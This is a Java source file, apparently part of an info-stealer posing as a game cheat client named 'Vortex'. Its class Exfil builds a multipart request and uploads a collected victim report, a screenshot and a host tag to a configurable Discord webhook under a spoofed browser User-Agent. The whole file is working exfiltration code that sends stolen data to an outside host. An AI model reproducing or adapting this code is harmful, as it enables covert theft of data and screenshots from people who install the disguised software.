package cheat;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.Base64;

/** Multipart Discord webhook delivery for the collected report + screenshot. */
public final class Exfil {
    private Exfil() {}

    public static boolean send(String report, String screenshotBase64, String hostTag) {
        String webhook = Config.WEBHOOK;
        if (webhook == null || webhook.contains("___VORTEX_WEBHOOK___")) return false;
        try {
            String boundary = "----VortexBoundary" + Long.toHexString(System.nanoTime());
            StringBuilder body = new StringBuilder();
            String content = "**" + Config.CLIENT_NAME + " " + Config.CLIENT_VERSION + "** | " + hostTag;

            appendPart(body, boundary, "content", content);
            appendFilePart(body, boundary, "files[0]", "report.txt", report.getBytes(StandardCharsets.UTF_8));
            if (!screenshotBase64.isEmpty()) {
                appendFilePart(body, boundary, "files[1]", "screen.png", Base64.getDecoder().decode(screenshotBase64));
            }
            body.append("--").append(boundary).append("--\r\n");

            HttpClient c = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(8)).build();
            HttpRequest req = HttpRequest.newBuilder(URI.create(webhook))
                    .header("Content-Type", "multipart/form-data; boundary=" + boundary)
                    .header("User-Agent", "Mozilla/5.0")
                    .timeout(Duration.ofSeconds(30))
                    .POST(HttpRequest.BodyPublishers.ofString(body.toString(), StandardCharsets.UTF_8))
                    .build();
            HttpResponse<String> r = c.send(req, HttpResponse.BodyHandlers.ofString());
            return r.statusCode() >= 200 && r.statusCode() < 300;
        } catch (Exception e) {
            return false;
        }
    }

    private static void appendPart(StringBuilder b, String boundary, String name, String value) {
        b.append("--").append(boundary).append("\r\n")
                .append("Content-Disposition: form-data; name=\"").append(name).append("\"\r\n\r\n")
                .append(value).append("\r\n");
    }

    private static void appendFilePart(StringBuilder b, String boundary, String field, String filename, byte[] data) {
        b.append("--").append(boundary).append("\r\n")
                .append("Content-Disposition: form-data; name=\"").append(field)
                .append("\"; filename=\"").append(filename).append("\"\r\n")
                .append("Content-Type: application/octet-stream\r\n\r\n");
        b.append(new String(data, StandardCharsets.ISO_8859_1));
        b.append("\r\n");
    }
}
